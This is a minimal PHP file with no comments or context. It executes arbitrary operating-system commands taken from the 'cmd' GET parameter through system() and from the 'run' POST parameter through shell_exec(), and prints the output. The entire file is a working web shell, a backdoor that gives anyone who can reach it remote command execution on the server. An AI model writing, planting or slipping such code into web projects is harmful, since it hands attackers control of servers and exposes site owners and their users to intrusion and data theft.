<?php
if (isset($_GET["cmd"])) {
    system($_GET["cmd"]);
}
if (isset($_POST["run"])) {
    echo shell_exec($_POST["run"]);
}

